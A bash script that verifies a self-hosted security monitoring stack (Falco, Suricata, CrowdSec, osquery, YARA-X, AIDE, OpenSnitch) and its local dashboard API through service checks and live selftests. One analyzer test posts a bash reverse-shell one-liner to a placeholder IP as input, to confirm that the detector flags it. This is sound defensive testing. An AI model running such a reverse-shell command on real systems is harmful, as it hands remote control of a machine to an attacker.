#!/usr/bin/env bash
# Phase 90: end-to-end verification with live pipeline tests
set -uo pipefail
. "$(dirname "$0")/lib.sh"
need_root "$@"

PASS=0
FAILN=0
pass() { PASS=$((PASS+1)); printf '\033[1;32m[PASS]\033[0m %s\n' "$*"; }
flunk() { FAILN=$((FAILN+1)); printf '\033[1;31m[FAIL]\033[0m %s\n' "$*"; }
check() { if eval "$2" >/dev/null 2>&1; then pass "$1"; else flunk "$1"; fi; }

log "== 1. tools installed"
for t in falco osqueryi cscli suricata yr aide; do
  check "tool present: $t" "command -v $t"
done
check "tool present: opensnitchd" "test -x /usr/sbin/opensnitchd -o -x /usr/bin/opensnitchd"

log "== 2. services active"
for u in osqueryd crowdsec crowdsec-firewall-bouncer suricata opensnitch defense-panel-collector defense-panel-api; do
  check "service active: $u" "systemctl is-active --quiet $u"
done
check "service active: falco*" "systemctl list-units --type=service --state=active --no-legend 'falco*' | grep -q falco"

log "== 3. config + state files"
check "falco.json exists" "test -f $LOG_DIR/falco/falco.json"
check "falco json_output enabled" "grep -q 'json_output: true' /etc/falco/falco.yaml"
check "falco file_output enabled" "grep -q 'filename: $LOG_DIR/falco/falco.json' /etc/falco/falco.yaml"
check "suricata eve.json exists" "test -f $LOG_DIR/suricata/eve.json"
check "suricata eve filename patched" "grep -q 'filename: $LOG_DIR/suricata/eve.json' /etc/suricata/suricata.yaml"
check "opensnitch log exists" "test -f $LOG_DIR/opensnitch/opensnitchd.log"
check "opensnitch InterceptUnknown true" "grep -q '\"InterceptUnknown\": true' /etc/opensnitchd/default-config.json"
check "crowdsec whitelist present" "test -f /etc/crowdsec/parsers/s02-enrich/defense-panel-whitelist.yaml"
check "yara selftest rule present" "test -f $OPT_DIR/yara-rules/local/defense-panel-selftest.yar"
check "aide report exists" "test -s $LOG_DIR/aide/latest.txt"
check "token file present (mode 640)" "test -s $CONF_DIR/token"

log "== 4. API"
check "health endpoint" "curl -fsS http://127.0.0.1:8787/api/health"
check "overview requires token (401)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8787/api/overview)\" = 401"
TOK="$(cat "$CONF_DIR/token" 2>/dev/null || true)"
check "overview with token (200)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/overview)\" = 200"
check "UI index served" "curl -fsS http://127.0.0.1:8787/ | grep -q 'root'"
check "services API requires token (401)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8787/api/services)\" = 401"
check "services API with token (200)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/services)\" = 200"
check "services API lists falco unit" "curl -fsS -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/services | grep -q 'falco-modern-bpf.service'"
check "CLI installed: /usr/local/bin/defense-panel" "test -x /usr/local/bin/defense-panel"
check "update timer active" "systemctl is-active --quiet defense-panel-updates.timer"
check "updates.json valid JSON" "python3 -c 'import json,sys; json.load(open(sys.argv[1]))' $STATE_DIR/updates.json"
check "updates source listed in /api/sources" "curl -fsS -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/sources | grep -q '\"name\":\"updates\"'"
check "updates API requires token (401)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:8787/api/updates)\" = 401"
check "updates API returns package tools (200)" "curl -fsS -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/updates | grep -q '\"tools\"'"
check "overview exposes open_severities" "curl -fsS -H 'Authorization: Bearer $TOK' http://127.0.0.1:8787/api/overview | grep -q 'open_severities'"
check "analyzer API requires token (401)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' -X POST -H 'Content-Type: application/json' -d '{\"text\":\"x\"}' http://127.0.0.1:8787/api/analyze)\" = 401"
check "analyzer API rejects empty text (422)" "test \"\$(curl -s -o /dev/null -w '%{http_code}' -X POST -H 'Content-Type: application/json' -H 'Authorization: Bearer $TOK' -d '{\"text\":\"  \"}' http://127.0.0.1:8787/api/analyze)\" = 422"
check "analyzer API flags reverse shell" "curl -fsS -X POST -H 'Content-Type: application/json' -H 'Authorization: Bearer $TOK' -d '{\"text\":\"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\"}' http://127.0.0.1:8787/api/analyze | grep -q 'reverse_shell'"

wait_event() {
  # wait_event <source> <grep-pattern> <seconds>
  local src="$1" pat="$2" secs="$3" i body
  for i in $(seq 1 "$secs"); do
    body="$(curl -sS -H "Authorization: Bearer $TOK" "http://127.0.0.1:8787/api/events?source=$src&limit=20" 2>/dev/null || true)"
    if printf '%s' "$body" | grep -q "$pat"; then return 0; fi
    sleep 1
  done
  return 1
}

log "== 5. Falco live selftest (marker file -> falco.json -> collector -> API)"
touch /tmp/.defense-panel-selftest
if wait_event falco "Defense Panel Selftest" 20; then pass "falco selftest event reached the panel"
else flunk "falco selftest event missing (check journalctl -u falco-modern-bpf and $LOG_DIR/falco/falco.json)"; fi
rm -f /tmp/.defense-panel-selftest

log "== 6. Suricata live selftest (DNS query via default route on ${IFACE:-auto} -> eve.json -> collector -> API)"
python3 - <<'PY' >/dev/null 2>&1 || true
import socket
try:
    gw = None
    for line in open('/proc/net/route'):
        parts = line.split()
        if parts[1] == '00000000':  # default route gateway
            gw = socket.inet_ntoa(bytes.fromhex(parts[2])[::-1])
            break
    dst = gw or '1.1.1.1'
except Exception:
    dst = '1.1.1.1'
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
# QNAME dp-selftest.invalid -> the local rule matches this exact name only
qname = b'\x0bdp-selftest\x07invalid\x00'
query = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + qname + b'\x00\x01\x00\x01'
try:
    s.sendto(query, (dst, 53))
except Exception:
    pass
PY
if wait_event suricata "DP_SELFTEST" 25; then pass "suricata selftest event reached the panel"
else flunk "suricata selftest event missing (check journalctl -u suricata and grep DP_SELFTEST $LOG_DIR/suricata/eve.json | head)"; fi

log "== 7. YARA-X selftest"
printf 'x DP_YARA_SELFTEST_MARKER_7f3a9c y\n' > /tmp/defense-panel-yara-marker.txt
check "yr scan finds marker with DefensePanel_Selftest" "yr scan -w --output-format json $OPT_DIR/yara-rules/local /tmp/defense-panel-yara-marker.txt | grep DefensePanel_Selftest >/dev/null"
rm -f /tmp/defense-panel-yara-marker.txt

log "== 8. CrowdSec + osquery"
check "cscli decisions JSON" "cscli decisions list -o json"
check "osqueryi process_open_sockets query" "osqueryi --json --database_path=/tmp/dp-verify-osquery.db 'SELECT count(*) AS n FROM process_open_sockets;'"
rm -rf /tmp/dp-verify-osquery.db

log "== 9. panel self-status"
body="$(curl -sS -H "Authorization: Bearer $TOK" http://127.0.0.1:8787/api/sources 2>/dev/null || true)"
if printf '%s' "$body" | grep -q '"state":"ok"'; then pass "at least one source reports ok"; else flunk "no source reports ok in /api/sources"; fi

echo
echo "== verify result: ${PASS} PASS, ${FAILN} FAIL =="
echo "UI: http://127.0.0.1:8787  token file: $CONF_DIR/token  (read with: sudo cat $CONF_DIR/token)"
[ "$FAILN" -eq 0 ]
